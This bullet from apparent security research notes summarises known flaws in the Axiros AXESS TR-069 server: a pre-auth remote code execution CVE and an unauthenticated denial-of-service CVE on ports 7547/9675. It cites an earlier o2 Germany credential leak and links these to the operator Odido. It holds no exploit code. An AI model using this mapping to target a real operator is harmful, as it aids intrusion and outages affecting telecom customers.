- **External (page 26):** Axiros AXESS had CVE-2024-33898 (pre-auth RCE, northbound) and CVE-2024-56316 (unauthenticated persistent DoS via crafted INFORM on 7547/9675; fix in 5.2.1 unverified). Precedent: o2 Germany RT-SA-2015-005 — hardcoded ACS login, spoofed Informs returned other customers' SIP credentials. Odido's AXESS version unknown.
